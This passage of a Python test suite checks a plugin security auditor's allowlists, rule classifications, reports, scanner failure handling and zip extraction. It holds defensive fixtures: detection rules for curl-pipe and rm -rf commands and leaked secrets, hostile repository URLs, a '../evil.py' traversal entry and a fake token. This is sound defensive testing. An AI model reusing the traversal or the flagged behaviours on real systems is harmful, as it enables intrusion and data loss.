                    name = self._write_allowlist([self._exception(rule_id, rejected)])
                    try:
                        with self.assertRaises(ValueError):
                            ap.load_allowlist(name, policy=policy)
                    finally:
                        os.unlink(name)

                exceptions = self._make_allowlist(
                    [self._exception(rule_id, current_sha)], policy=policy
                )
                finding = self._block_finding(rule_id)
                findings, decisions = ap.apply_allowlist(
                    [finding],
                    exceptions,
                    "https://github.com/owner/repo",
                    "1.0.0",
                    current_sha,
                    policy=policy,
                )
                self.assertTrue(findings[0].allowlisted)
                self.assertEqual(len(decisions), 1)

    def test_new_blockable_rule_immediately_requires_exact_hash(self):
        policy = ap._default_policy()
        policy["blockable_rules"].append("ROOT_ACCESS")
        name = self._write_allowlist([self._exception("ROOT_ACCESS", "any")])
        try:
            with self.assertRaises(ValueError):
                ap.load_allowlist(name, policy=policy)
        finally:
            os.unlink(name)

    def test_non_blockable_rule_may_use_any_with_complete_scope(self):
        policy = ap._default_policy()
        exceptions = self._make_allowlist(
            [self._exception("ROOT_ACCESS", "any")], policy=policy
        )
        finding = self._block_finding("ROOT_ACCESS")

        findings, decisions = ap.apply_allowlist(
            [finding],
            exceptions,
            "https://github.com/owner/repo",
            "1.0.0",
            "a" * 64,
            policy=policy,
        )

        self.assertTrue(findings[0].allowlisted)
        self.assertEqual(len(decisions), 1)

    def test_load_canonicalizes_accepted_repository_scopes(self):
        for repository in (
            "Owner/Repo",
            "https://github.com/Owner/Repo",
            "HTTPS://GitHub.COM/Owner/Repo/",
        ):
            with self.subTest(repository=repository):
                entry = {
                    **self._exception("ROOT_ACCESS", "a" * 64),
                    "repository": repository,
                }

                exceptions = self._make_allowlist([entry])

                self.assertEqual(exceptions[0]["repository"], "owner/repo")

    def test_load_rejects_hostile_and_malformed_repository_scopes(self):
        invalid_repositories = (
            "https://evil.example/owner/repo",
            "http://github.com/owner/repo",
            "https://user@github.com/owner/repo",
            "https://github.com:443/owner/repo",
            "https://github.com/owner/repo?ref=main",
            "https://github.com/owner/repo#readme",
            "https://github.com/owner/repo/extra",
            "https://github.com/owner/repo.git",
            "owner",
            "owner/repo/",
            "owner//repo",
            "owner/..",
            "owner/repo.git",
            "owner%2Frewrite/repo",
            "owner/repo%5Cother",
            "owner/repo?ref=main",
        )

        for repository in invalid_repositories:
            with self.subTest(repository=repository):
                entry = {
                    **self._exception("ROOT_ACCESS", "a" * 64),
                    "repository": repository,
                }

                with self.assertRaisesRegex(
                    ValueError, "Allowlist entry 0 has invalid repository"
                ):
                    self._make_allowlist([entry])

    def test_invalid_repository_fails_loading_before_no_findings_can_bypass_it(self):
        entry = {
            **self._exception("ROOT_ACCESS", "a" * 64),
            "repository": "https://evil.example/owner/repo",
        }

        with self.assertRaises(ValueError):
            exceptions = self._make_allowlist([entry])
            ap.apply_allowlist(
                [],
                exceptions,
                "https://github.com/owner/repo",
                "1.0.0",
                "a" * 64,
            )

    def test_load_rejects_repository_scope_collisions_after_canonicalization(self):
        first = {
            **self._exception("ROOT_ACCESS", "a" * 64),
            "repository": "Owner/Repo",
        }
        second = {
            **self._exception("ROOT_ACCESS", "a" * 64),
            "repository": "https://github.com/owner/repo/",
        }

        with self.assertRaisesRegex(
            ValueError,
            "Allowlist entries 0 and 1 collide after repository canonicalization",
        ):
            self._make_allowlist([first, second])

    def test_invalid_allowlist_raises(self):
        with tempfile.NamedTemporaryFile("w", suffix=".yml", delete=False) as f:
            f.write(
                "version: '1'\nexceptions:\n  - rule: ONLY_RULE\n    reason: x\n    approved_by: y\n"
            )
            name = f.name
        try:
            with self.assertRaises(ValueError):
                ap.load_allowlist(name)
        finally:
            os.unlink(name)

    def test_missing_required_scope_fields_raise(self):
        for field in ("release", "artifact_sha256", "expires"):
            with self.subTest(field=field):
                base = {
                    "repository": "owner/repo",
                    "release": "1.0.0",
                    "artifact_sha256": "a" * 64,
                    "rule": "ROOT_ACCESS",
                    "reason": "test",
                    "approved_by": "reviewer",
                    "expires": "2027-01-01",
                }
                base.pop(field)
                with tempfile.NamedTemporaryFile("w", suffix=".yml", delete=False) as f:
                    f.write("version: '1'\nexceptions:\n")
                    f.write("  -\n")
                    for k, v in base.items():
                        f.write(f'    {k}: "{v}"\n')
                    name = f.name
                try:
                    with self.assertRaises(ValueError):
                        ap.load_allowlist(name)
                finally:
                    os.unlink(name)

    def test_expired_entry_warning(self):
        excs = [
            {
                "repository": "owner/repo",
                "rule": "ROOT_ACCESS",
                "reason": "test",
                "approved_by": "reviewer",
                "expires": "2000-01-01",
            }
        ]
        warnings = ap.check_allowlist_expiry(excs)
        self.assertTrue(any("expired" in w.lower() for w in warnings))

    def test_future_expiry_no_warning(self):
        future = (datetime.date.today() + datetime.timedelta(days=365)).isoformat()
        excs = [
            {
                "repository": "owner/repo",
                "rule": "ROOT_ACCESS",
                "reason": "test",
                "approved_by": "reviewer",
                "expires": future,
            }
        ]
        warnings = ap.check_allowlist_expiry(excs)
        self.assertEqual(warnings, [])


# ---------------------------------------------------------------------------
# Policy loading
# ---------------------------------------------------------------------------


class TestPolicyLoading(unittest.TestCase):
    def test_load_defaults_when_file_absent(self):
        policy = ap.load_policy("/nonexistent/policy.yml")
        self.assertEqual(policy["enforcement"]["mode"], "report-only")
        self.assertIn("archive", policy)

    def test_load_policy_merges_with_defaults(self):
        with tempfile.NamedTemporaryFile("w", suffix=".yml", delete=False) as f:
            f.write("version: '1'\nenforcement:\n  mode: enforce\n")
            name = f.name
        try:
            policy = ap.load_policy(name)
            self.assertEqual(policy["enforcement"]["mode"], "enforce")
            # Defaults still present
            self.assertIn("archive", policy)
        finally:
            os.unlink(name)

    def test_repository_policy_enables_semgrep_as_optional(self):
        policy_path = Path(ap.__file__).with_name("security-policy.yml")
        policy = ap.load_policy(str(policy_path))

        self.assertEqual(
            policy["scanners"]["semgrep"],
            {"enabled": True, "required": False},
        )

    def test_unknown_rule_classification_override_is_rejected(self):
        with tempfile.NamedTemporaryFile("w", suffix=".yml", delete=False) as f:
            f.write(
                "version: '1'\n"
                "rule_classifications:\n"
                "  PRIVILEGE_SDUO: PASS_WITH_WARNINGS\n"
            )
            name = f.name
        try:
            with self.assertRaisesRegex(ValueError, "PRIVILEGE_SDUO"):
                ap.load_policy(name)
        finally:
            os.unlink(name)

    def test_invalid_rule_classification_tier_is_rejected(self):
        with tempfile.NamedTemporaryFile("w", suffix=".yml", delete=False) as f:
            f.write("version: '1'\nrule_classifications:\n  PRIVILEGE_SUDO: IGNORE\n")
            name = f.name
        try:
            with self.assertRaisesRegex(ValueError, "IGNORE"):
                ap.load_policy(name)
        finally:
            os.unlink(name)

    def test_rule_classification_override_changes_context_hash(self):
        first = ap._default_policy()
        second = ap._default_policy()
        first["rule_classifications"]["PRIVILEGE_SUDO"] = "PASS_WITH_WARNINGS"
        second["rule_classifications"]["PRIVILEGE_SUDO"] = "MANUAL_REVIEW"

        self.assertNotEqual(
            ap.compute_audit_context_hash(first, []),
            ap.compute_audit_context_hash(second, []),
        )


class TestRuleClassificationOverrides(unittest.TestCase):
    def _policy(self, overrides: dict[str, str]) -> dict:
        policy = ap._default_policy()
        policy["rule_classifications"] = overrides
        return policy

    def test_demoted_rule_still_fires_as_warning(self):
        findings = ap.scan_text_content(
            'subprocess.run(["sudo", "systemctl", "restart", "service"])',
            "main.py",
            ".py",
        )

        ap.apply_rule_classification_overrides(
            findings,
            self._policy({"PRIVILEGE_SUDO": "PASS_WITH_WARNINGS"}),
        )

        sudo_finding = next(f for f in findings if f.rule_id == "PRIVILEGE_SUDO")
        self.assertEqual(sudo_finding.classification, "PASS_WITH_WARNINGS")
        self.assertEqual(ap.classify_findings(findings)[0], "MANUAL_REVIEW")

        ap.apply_rule_classification_overrides(
            findings,
            self._policy(
                {
                    "PRIVILEGE_SUDO": "PASS_WITH_WARNINGS",
                    "PRIVILEGE_SYSTEMCTL": "PASS_WITH_WARNINGS",
                }
            ),
        )
        self.assertEqual(ap.classify_findings(findings)[0], "PASS_WITH_WARNINGS")
        self.assertEqual(
            {f.rule_id for f in findings},
            {"EXEC_SUBPROCESS_RUN", "PRIVILEGE_SUDO", "PRIVILEGE_SYSTEMCTL"},
        )

    def test_promoted_rule_escalates(self):
        findings = ap.scan_text_content(
            'subprocess.run(["true"])',
            "main.py",
            ".py",
        )

        ap.apply_rule_classification_overrides(
            findings,
            self._policy({"EXEC_SUBPROCESS_RUN": "MANUAL_REVIEW"}),
        )

        self.assertEqual(findings[0].classification, "MANUAL_REVIEW")
        self.assertEqual(ap.classify_findings(findings)[0], "MANUAL_REVIEW")

    def test_non_structural_block_rules_are_capped_at_manual_review(self):
        block_rule_ids = {
            "SHELL_CURL_PIPE",
            "DESTRUCTIVE_RM_RF",
            "DESTRUCTIVE_RM_RF_SHELL",
            "SECRET_PRIVATE_KEY_HEADER",
            "SECRET_PASSWORD_LITERAL",
            "SECRET_GENERIC_API_KEY",
        }
        findings = [
            ap.Finding(
                rule_id=rule_id,
                severity="critical",
                classification="BLOCK",
                path="fixture",
                line=1,
                message="fixture",
                evidence="",
                scanner="fixture",
            )
            for rule_id in block_rule_ids
        ]

        ap.apply_rule_classification_overrides(
            findings,
            self._policy({"PRIVILEGE_SUDO": "PASS_WITH_WARNINGS"}),
        )

        self.assertTrue(all(f.classification == "MANUAL_REVIEW" for f in findings))
        self.assertEqual(ap.classify_findings(findings)[0], "MANUAL_REVIEW")


# ---------------------------------------------------------------------------
# Report generation
# ---------------------------------------------------------------------------


class TestReportGeneration(unittest.TestCase):
    def _sample_report(self) -> ap.AuditReport:
        report = ap.AuditReport(
            audit_timestamp="2026-01-01T00:00:00Z",
            repository="https://github.com/owner/plugin",
            release="1.0.0",
            artifact_url="https://example.com/plugin.zip",
            artifact_sha256="a" * 64,
            plugin_name="TestPlugin",
            final_classification="PASS",
            risk_score=0,
        )
        report.findings = [
            ap.Finding(
                rule_id="EXEC_OS_SYSTEM",
                severity="high",
                classification="MANUAL_REVIEW",
                path="main.py",
                line=42,
                message="os.system() call",
                evidence="os.system('ls')",
                scanner="decky-static-rules",
            )
        ]
        return report

    def test_json_report_is_deterministic(self):
        report = self._sample_report()
        json1 = ap.generate_json_report(report)
        json2 = ap.generate_json_report(report)
        self.assertEqual(json1, json2)

    def test_json_report_is_valid_json(self):
        report = self._sample_report()
        data = json.loads(ap.generate_json_report(report))
        self.assertEqual(data["plugin_name"], "TestPlugin")
        self.assertIn("findings", data)

    def test_json_report_has_required_fields(self):
        report = self._sample_report()
        data = json.loads(ap.generate_json_report(report))
        for field in (
            "schema_version",
            "audit_timestamp",
            "repository",
            "artifact_sha256",
            "final_classification",
            "findings",
        ):
            self.assertIn(field, data, f"Missing field: {field}")

    def test_markdown_report_contains_classification(self):
        report = self._sample_report()
        report.final_classification = "BLOCK"
        md = ap.generate_markdown_report(report)
        self.assertIn("BLOCK", md)
        self.assertIn("TestPlugin", md)

    def test_markdown_redacts_secrets_in_evidence(self):
        report = self._sample_report()
        report.findings = [
            ap.Finding(
                rule_id="SECRET_GITHUB_TOKEN",
                severity="critical",
                classification="BLOCK",
                path="config.py",
                line=5,
                message="GitHub token detected",
                evidence=ap.SECRET_REDACT,
                scanner="secrets-scanner",
            )
        ]
        report.final_classification = "BLOCK"
        md = ap.generate_markdown_report(report)
        self.assertIn(ap.SECRET_REDACT, md)
        # Should not contain an actual token value
        self.assertNotIn("ghp_", md)

    def test_reports_disclose_generated_extensions_skipped_by_static_rules(self):
        report = self._sample_report()
        report.archive_stats = ap.ArchiveStats(
            static_scan_skipped_extensions={".json": 2, ".map": 1}
        )
        data = json.loads(ap.generate_json_report(report))
        self.assertEqual(
            data["archive_stats"]["static_scan_skipped_extensions"],
            {".json": 2, ".map": 1},
        )
        markdown = ap.generate_markdown_report(report)
        self.assertIn("Static source rules skipped", markdown)
        self.assertIn(".json: 2, .map: 1", markdown)

    def test_write_reports_produces_files(self):
        report = self._sample_report()
        with tempfile.TemporaryDirectory() as tmp:
            json_path, md_path = ap.write_reports([report], tmp)
            self.assertTrue(os.path.exists(json_path))
            self.assertTrue(os.path.exists(md_path))
            data = json.loads(Path(json_path).read_text())
            self.assertEqual(data["report_count"], 1)

    def test_run_summary_reports_classifications_and_top_rule_rates(self):
        reports = [
            ap.AuditReport(
                repository="one",
                final_classification="MANUAL_REVIEW",
                findings=[
                    ap.Finding(
                        rule_id="PRIVILEGE_SUDO",
                        severity="high",
                        classification="MANUAL_REVIEW",
                        path="one.py",
                        line=line,
                        message="sudo",
                        evidence="",
                        scanner="fixture",
                    )
                    for line in (1, 2)
                ],
            ),
            ap.AuditReport(
                repository="two",
                final_classification="PASS_WITH_WARNINGS",
                findings=[
                    ap.Finding(
                        rule_id="PRIVILEGE_SUDO",
                        severity="high",
                        classification="PASS_WITH_WARNINGS",
                        path="two.py",
                        line=1,
                        message="sudo",
                        evidence="",
                        scanner="fixture",
                    )
                ],
            ),
            ap.AuditReport(repository="three", final_classification="PASS"),
        ]

        summary = ap.generate_run_summary(reports)

        self.assertIn("Total releases audited: **3**", summary)
        self.assertIn("| MANUAL_REVIEW | 1 |", summary)
        self.assertIn("| PASS_WITH_WARNINGS | 1 |", summary)
        self.assertIn("| PASS | 1 |", summary)
        self.assertIn("| PRIVILEGE_SUDO | 2 | 66.67% |", summary)


# ---------------------------------------------------------------------------
# Scanner failure handling
# ---------------------------------------------------------------------------


class TestScannerFailure(unittest.TestCase):
    def test_unavailable_scanner_does_not_report_pass(self):
        """A scanner marked unavailable must not be treated as 'passed'."""
        status = ap.ScannerStatus(name="clamav", status="unavailable")
        self.assertNotEqual(status.status, "passed")

    def test_failed_scanner_recorded_as_failed(self):
        """When a scanner exits with an error, status must be 'failed', not 'passed'."""
        import subprocess as _subprocess

        with patch("shutil.which", return_value="/usr/bin/clamscan"):
            with patch("subprocess.run") as mock_run:
                mock_run.side_effect = _subprocess.TimeoutExpired(["clamscan"], 120)
                status, findings = ap.run_clamav("/tmp/fake", ap._default_policy())
        # Status must not be 'passed' when scanner errored
        self.assertNotEqual(status.status, "passed")

    def test_clamd_mode_scans_through_daemon_and_fails_closed_when_unreachable(self):
        outcomes = iter(
            [
                (False, "/tmp/fake/evil.js: Eicar-Test-Signature FOUND\n", ""),
                (False, "", "ERROR: Could not connect to clamd on LocalSocket"),
            ]
        )
        commands = []

        def fake_run(args, _name, timeout=120):
            commands.append(args)
            return next(outcomes)

        with (
            patch.dict(os.environ, {"CLAMD_CONFIG_FILE": "/run/clamd.conf"}),
            patch("shutil.which", return_value="/usr/bin/clamdscan"),
            patch.object(ap, "_run_scanner", side_effect=fake_run),
        ):
            found_status, found = ap.run_clamav("/tmp/fake", ap._default_policy())
            down_status, down = ap.run_clamav("/tmp/fake", ap._default_policy())

        self.assertEqual(
            commands[0][:2], ["clamdscan", "--config-file=/run/clamd.conf"]
        )
        self.assertEqual(found_status.status, "found_issue")
        self.assertEqual([f.classification for f in found], ["BLOCK"])
        self.assertEqual(down_status.status, "failed")
        self.assertEqual(down, [])

    def test_step_summary_truncates_release_details_to_github_limit(self):
        with (
            patch.object(ap, "generate_run_summary", return_value="# Run\n"),
            patch.object(ap, "generate_markdown_report", return_value="x" * 10_000),
        ):
            large = ap.build_step_summary(list(range(300)), verdicts=None)
            small = ap.build_step_summary(list(range(3)), verdicts=None)

        self.assertLessEqual(len(large.encode("utf-8")), ap.STEP_SUMMARY_MAX_BYTES)
        self.assertIn("truncated", large)
        self.assertEqual(small.count("x" * 10_000), 3)
        self.assertNotIn("truncated", small)

    def test_trivy_unavailable_returns_unavailable_status(self):
        with patch("shutil.which", return_value=None):
            status, findings = ap.run_trivy("/tmp/fake", ap._default_policy())
        self.assertEqual(status.status, "unavailable")
        self.assertEqual(findings, [])

    def test_semgrep_unavailable_returns_unavailable_status(self):
        # semgrep is disabled by default; use an enabled policy to test unavailability
        policy = ap._default_policy()
        policy["scanners"]["semgrep"] = {"enabled": True, "required": False}
        with patch("shutil.which", return_value=None):
            status, findings = ap.run_semgrep("/tmp/fake", policy)
        self.assertEqual(status.status, "unavailable")
        self.assertEqual(findings, [])


class TestSemgrepSeverityMapping(unittest.TestCase):
    def _policy(self) -> dict:
        p = ap._default_policy()
        p["scanners"]["semgrep"] = {"enabled": True, "required": False}
        return p

    def _run_with_severity(self, severity: str):
        payload = json.dumps(
            {
                "results": [
                    {
                        "check_id": "rule.id",
                        "path": "/tmp/fake/main.py",
                        "start": {"line": 3},
                        "extra": {"severity": severity, "message": "x", "lines": "x"},
                    }
                ]
            }
        )
        with (
            patch("shutil.which", return_value="/usr/bin/semgrep"),
            patch.object(ap, "_run_scanner", return_value=(True, payload, "")),
        ):
            return ap.run_semgrep("/tmp/fake", self._policy())

    def _run(self, stdout: str, ok: bool):
        with (
            patch("shutil.which", return_value="/usr/bin/semgrep"),
            patch.object(
                ap,
                "_run_scanner",
                return_value=(ok, stdout, "semgrep exited nonzero"),
            ),
        ):
            return ap.run_semgrep("/tmp/fake", self._policy())

    def test_valid_json_nonzero_exit_preserves_findings_but_fails(self):
        payload = json.dumps(
            {
                "results": [
                    {
                        "check_id": "rule.id",
                        "path": "/tmp/fake/main.py",
                        "start": {"line": 3},
                        "extra": {
                            "severity": "ERROR",
                            "message": "x",
                            "lines": "x",
                        },
                    }
                ]
            }
        )

        status, findings = self._run(payload, ok=False)

        self.assertEqual(status.status, "failed")
        self.assertEqual(len(findings), 1)

    def test_empty_output_nonzero_exit_fails(self):
        status, findings = self._run("", ok=False)

        self.assertEqual(status.status, "failed")
        self.assertEqual(findings, [])

    def test_valid_json_zero_exit_passes(self):
        status, findings = self._run(json.dumps({"results": []}), ok=True)

        self.assertEqual(status.status, "passed")
        self.assertEqual(findings, [])

    def test_uses_vendored_rules_without_registry_or_telemetry(self):
        calls = []

        def fake_run(args, name, timeout=120):
            calls.append((args, name, timeout))
            return True, json.dumps({"results": []}), ""

        with (
            patch("shutil.which", return_value="/usr/bin/semgrep"),
            patch.object(ap, "_run_scanner", side_effect=fake_run),
        ):
            status, findings = ap.run_semgrep("/tmp/fake", self._policy())

        self.assertEqual(status.status, "passed")
        self.assertEqual(findings, [])
        args = calls[0][0]
        self.assertNotIn("auto", args)
        self.assertIn("--metrics=off", args)
        self.assertIn("--disable-version-check", args)
        config_path = Path(args[args.index("--config") + 1])
        self.assertEqual(config_path.name, "semgrep-rules.yml")
        self.assertTrue(config_path.is_file())

    def test_error_maps_to_high_manual_review(self):
        status, findings = self._run_with_severity("ERROR")
        self.assertEqual(status.status, "found_issue")
        self.assertEqual(findings[0].severity, "high")
        self.assertEqual(findings[0].classification, "MANUAL_REVIEW")
        classification, _score = ap.classify_findings(findings)
        self.assertEqual(classification, "MANUAL_REVIEW")

    def test_warning_maps_to_medium_manual_review(self):
        _, findings = self._run_with_severity("WARNING")
        self.assertEqual(findings[0].severity, "medium")
        self.assertEqual(findings[0].classification, "MANUAL_REVIEW")

    def test_info_maps_to_info_pass_with_warnings(self):
        _, findings = self._run_with_severity("INFO")
        self.assertEqual(findings[0].severity, "info")
        self.assertEqual(findings[0].classification, "PASS_WITH_WARNINGS")

    def test_unknown_maps_conservatively(self):
        _, findings = self._run_with_severity("NOTICE")
        self.assertEqual(findings[0].severity, "high")
        self.assertEqual(findings[0].classification, "MANUAL_REVIEW")


class TestLegacySourceArtifactDiffRemoved(unittest.TestCase):
    def test_removed_legacy_source_artifact_entrypoints_are_absent(self):
        self.assertFalse(hasattr(ap, "compare_source_and_artifact"))
        self.assertFalse(hasattr(ap, "_resolve_ref_to_tree_sha"))
        self.assertFalse(hasattr(ap, "_fetch_source_tree"))
        self.assertFalse(hasattr(ap, "_download_source_archive"))
        self.assertFalse(hasattr(ap, "get_repo_file_raw"))
        self.assertNotIn("source_repo", ap.run_trivy.__code__.co_varnames)


class TestSafeExtraction(unittest.TestCase):
    def test_safe_extraction_succeeds(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("plugin/main.py", "print('hello')")
        zip_path = _make_temp_zip(buf.getvalue())
        try:
            with tempfile.TemporaryDirectory() as dest:
                extracted = ap.safe_extract_zip(zip_path, dest)
                self.assertIn("plugin/main.py", extracted)
        finally:
            os.unlink(zip_path)

    def test_extraction_blocks_traversal(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("../evil.py", "bad")
        zip_path = _make_temp_zip(buf.getvalue())
        try:
            with tempfile.TemporaryDirectory() as dest:
                with self.assertRaises(ValueError):
                    ap.safe_extract_zip(zip_path, dest)
        finally:
            os.unlink(zip_path)


# ---------------------------------------------------------------------------
# End-to-end audit (mocked network)
# ---------------------------------------------------------------------------


class TestAuditRepositoryMocked(unittest.TestCase):
    """Smoke tests for audit_repository with all network calls mocked."""

    def setUp(self):
        self.resolve_patcher = patch.object(
            ap,
            "_resolve_ref_to_commit_and_tree_sha",
            return_value=("a" * 40, "tree123", None),
        )
        self.resolve_patcher.start()

    def tearDown(self):
        self.resolve_patcher.stop()

    def _make_simple_zip(self) -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr(
                "my-plugin/plugin.json",
                json.dumps({"name": "MyPlugin", "flags": []}),
            )
            zf.writestr("my-plugin/main.py", "# hello world\n")
        return buf.getvalue()

    def _make_zip_with_metadata(
        self, plugin_name: str | None, package_name: str | None
    ) -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            if plugin_name is not None:
                zf.writestr(
                    "my-plugin/plugin.json",
                    json.dumps({"name": plugin_name, "flags": []}),
                )
            if package_name is not None:
                zf.writestr(
                    "my-plugin/package.json", json.dumps({"name": package_name})
                )
            zf.writestr("my-plugin/main.py", "# hello world\n")
        return buf.getvalue()

    def _run_scanner_precision_fixture(self, plugin_flags=None):
        plugin_flags = [] if plugin_flags is None else plugin_flags
        token = "ghp_" + "A" * 36
        source_files = {
            "plugin.json": json.dumps(
                {
                    "name": "Syncthing",
                    "version": "1.0.0",
                    "flags": plugin_flags,
                }
            ).encode(),
            "package.json": json.dumps(
                {"name": "syncthing", "version": "1.0.0", "private": True}
            ).encode(),
            "main.py": (
                'import os\nimport subprocess\napi_key = os.environ.get("SYNCTHING_API_KEY")\n'
                'subprocess.run(["true"])\n'
            ).encode(),
        }
        artifact_files = {
            "syncthing/plugin.json": json.dumps(
                {
                    "name": "Syncthing",
                    "version": "1.0.1-dev.gabc",
                    "flags": plugin_flags,
                }
            ),
            "syncthing/package.json": json.dumps(
                {
                    "name": "syncthing",
                    "version": "1.0.1-dev.gabc",
                    "private": True,
                }
            ),
            "syncthing/main.py": source_files["main.py"],
            "syncthing/dist/index.js.map": json.dumps(
                {
                    "version": 3,
                    "sources": ["/home/deck/mount/build/src/index.ts"],
                    "token": token,
                }
            ),
        }
        zip_data = _make_zip(
            [_regular(path, content) for path, content in artifact_files.items()]
        )
        release = {
            "tag_name": "v1.0.1-dev.gabc",
            "prerelease": True,
            "assets": [
                {
                    "name": "syncthing.zip",
                    "id": 1,
                    "browser_download_url": "https://example.com/syncthing.zip",
                }
            ],
        }

        def fake_download(_url, dest_path, policy=None):
            del policy
            Path(dest_path).write_bytes(zip_data)
            return hashlib.sha256(zip_data).hexdigest()

        source_snapshot = self._build_source_snapshot(
            plugin_json=source_files["plugin.json"].encode("utf-8")
            if isinstance(source_files["plugin.json"], str)
            else source_files["plugin.json"],
            package_json=source_files["package.json"].encode("utf-8")
            if isinstance(source_files["package.json"], str)
            else source_files["package.json"],
            commit_sha="commit123",
            repository="https://github.com/owner/syncthing",
        )

        with (
            patch.object(
                ap,
                "get_repo_metadata",
                return_value={"default_branch": "main", "archived": False},
            ),
            patch.object(ap, "get_releases", return_value=[release]),
            patch.object(ap, "download_zip", side_effect=fake_download),
            patch.object(
                ap.audit_source_snapshot,
                "materialize_source_snapshot",
                return_value=source_snapshot,
            ),
            patch.object(
                ap,
                "run_clamav",
                return_value=(ap.ScannerStatus(name="clamav", status="passed"), []),
            ),
            patch.object(
                ap,
                "run_trivy",
                return_value=(ap.ScannerStatus(name="trivy", status="passed"), []),
            ),
            patch.object(
                ap,
                "run_semgrep",
                return_value=(ap.ScannerStatus(name="semgrep", status="skipped"), []),
            ),
            patch.object(
                ap,
                "compare_source_and_artifact_from_snapshot",
                return_value=(
                    {"ref": "v1.0.1-dev.gabc", "checked": True},
                    [],
                    ap.ScannerStatus(name="source-artifact-diff", status="passed"),
                ),
            ),
        ):
            return ap.audit_repository(
                "https://github.com/owner/syncthing",
                policy=ap._default_policy(),
                exceptions=[],
                skip_cache=True,
            )

    def _build_source_snapshot(
        self,
        *,
        plugin_json: bytes | None,
        package_json: bytes | None,
        repository: str = "https://github.com/owner/repo",
        commit_sha: str = "commit123",
        source_root: str | None = None,
    ) -> audit_source_snapshot.SourceSnapshot:
        snapshot_root = (
            Path(source_root)
            if source_root is not None
            else Path(tempfile.mkdtemp(prefix="audit-source-snapshot-"))
        )
        if source_root is None:
            self.addCleanup(lambda: shutil.rmtree(snapshot_root, ignore_errors=True))
        return audit_source_snapshot.SourceSnapshot(
            repository=repository,
            commit_sha=commit_sha,
            source_url=f"https://codeload.github.com/owner/repo/tar.gz/{commit_sha}",
            archive_sha256="0" * 64,
            archive_size_bytes=0,
            source_root=str(snapshot_root),
            inventory=tuple(),
            plugin_json=plugin_json,
            package_json=package_json,
        )

    def test_source_snapshot_is_used_for_trivy_and_diff_without_legacy_calls(self):
        release = {
            "tag_name": "v1.0.0",
            "assets": [
                {
                    "name": "plugin.zip",
                    "id": 1,
                    "browser_download_url": "https://example.com/my-plugin.zip",
                }
            ],
        }
        artifact_zip = _make_zip(
            [
                _regular(
                    "my-plugin/plugin.json",
                    json.dumps({"name": "ZipOnlyPlugin", "flags": []}),
                ),
                _regular(
                    "my-plugin/package.json",
                    json.dumps({"name": "zip-only-plugin"}),
                ),
                _regular("my-plugin/main.py", "# hello\n"),
            ]
        )
        source_file_payloads = {
            "plugin.json": json.dumps(
                {"name": "SourcePlugin", "version": "1.0.0", "flags": ["source-bound"]}
            ).encode(),
            "package.json": json.dumps({"name": "source-package"}).encode(),
            "plugin/main.py": b'print("source")\n',
        }
        meta = {"default_branch": "main", "archived": False}

        for label, commit_sha in (("lightweight", "a" * 40), ("annotated", "b" * 40)):
            with self.subTest(commit_type=label):
                source_top_dir = f"owner-my-plugin-{commit_sha[:8]}"
                source_archive = io.BytesIO()
                with tarfile.open(fileobj=source_archive, mode="w:gz") as tf:
                    for name, payload in source_file_payloads.items():
                        member_name = f"{source_top_dir}/{name}"
                        info = tarfile.TarInfo(member_name)
                        info.size = len(payload)
                        tf.addfile(info, io.BytesIO(payload))
                source_archive_bytes = source_archive.getvalue()
                policy = ap._default_policy()

                observed: dict[str, object] = {}
                download_calls: list[str] = []
                codeload_calls: list[tuple[str, dict[str, object]]] = []
                observed_paths: dict[str, str] = {}

                expected_source_url = (
                    f"https://codeload.github.com/owner/my-plugin/tar.gz/{commit_sha}"
                )

                class FakeResponse:
                    def __init__(self, payload: bytes):
                        self._payload = payload
                        self.headers = {"Content-Length": str(len(payload))}
                        self.status_code = 200

                    def raise_for_status(self):
                        return None

                    def iter_content(self, chunk_size: int = 8192):
                        for offset in range(0, len(self._payload), chunk_size):
                            yield self._payload[offset : offset + chunk_size]

                    def close(self):
                        return None

                class FakeSession:
                    def __init__(self):
                        self.headers: dict[str, str] = {}
                        self.auth = None

                    def get(self, url: str, **kwargs: object) -> FakeResponse:
                        codeload_calls.append((url, dict(kwargs)))
                        return FakeResponse(source_archive_bytes)

                fake_session = FakeSession()

                def fake_download(download_url, destination, policy=None):
                    del policy
                    download_calls.append(download_url)
                    Path(destination).write_bytes(artifact_zip)
                    return hashlib.sha256(artifact_zip).hexdigest()

                def fake_trivy(_artifact_root, _policy, source_root=None):
                    observed["trivy_root"] = source_root
                    return ap.ScannerStatus(name="trivy", status="passed"), []

                def fake_compare(extract_root, source_snapshot, ref):
                    del extract_root
                    observed["diff_root"] = source_snapshot.source_root
                    observed["diff_snapshot"] = source_snapshot
                    observed["diff_snapshot_id"] = id(source_snapshot)
                    observed["diff_ref"] = ref
                    return (
                        {"ref": ref, "checked": True},
                        [],
                        ap.ScannerStatus(name="source-artifact-diff", status="passed"),
                    )

                real_materialize = ap.audit_source_snapshot.materialize_source_snapshot

                def capture_materialize(
                    repository_url: str,
                    commit_sha: str,
                    destination: str,
                    **kwargs: object,
                ) -> audit_source_snapshot.SourceSnapshot:
                    snapshot = real_materialize(
                        repository_url, commit_sha, destination, **kwargs
                    )
                    observed["snapshot"] = snapshot
                    return snapshot

                real_check_plugin_json = ap.check_plugin_json

                def capture_plugin_json(data: bytes | None, path: str = "plugin.json"):
                    observed_paths["plugin"] = path
                    return real_check_plugin_json(data, path)

                real_check_package_json = ap.check_package_json

                def capture_package_json(
                    data: bytes | None, path: str = "package.json"
                ):
                    observed_paths["package"] = path
                    return real_check_package_json(data, path)

                with tempfile.TemporaryDirectory() as td:
                    with (
                        patch.object(
                            ap,
                            "_gh_get",
                            side_effect=AssertionError("legacy repository API used"),
                        ),
                        patch.object(
                            ap,
                            "_resolve_ref_to_commit_and_tree_sha",
                            return_value=(commit_sha, "tree123", None),
                        ) as resolve_commit,
                        patch.object(
                            ap,
                            "get_repo_metadata",
                            return_value=meta,
                        ),
                        patch.object(ap, "get_releases", return_value=[release]),
                        patch.object(ap, "download_zip", side_effect=fake_download),
                        patch.object(
                            ap,
                            "_gh_session",
                            new=fake_session,
                        ),
                        patch.object(
                            ap,
                            "run_clamav",
                            return_value=(
                                ap.ScannerStatus(name="clamav", status="passed"),
                                [],
                            ),
                        ),
                        patch.object(ap, "run_trivy", side_effect=fake_trivy),
                        patch.object(
                            ap,
                            "run_semgrep",
                            return_value=(
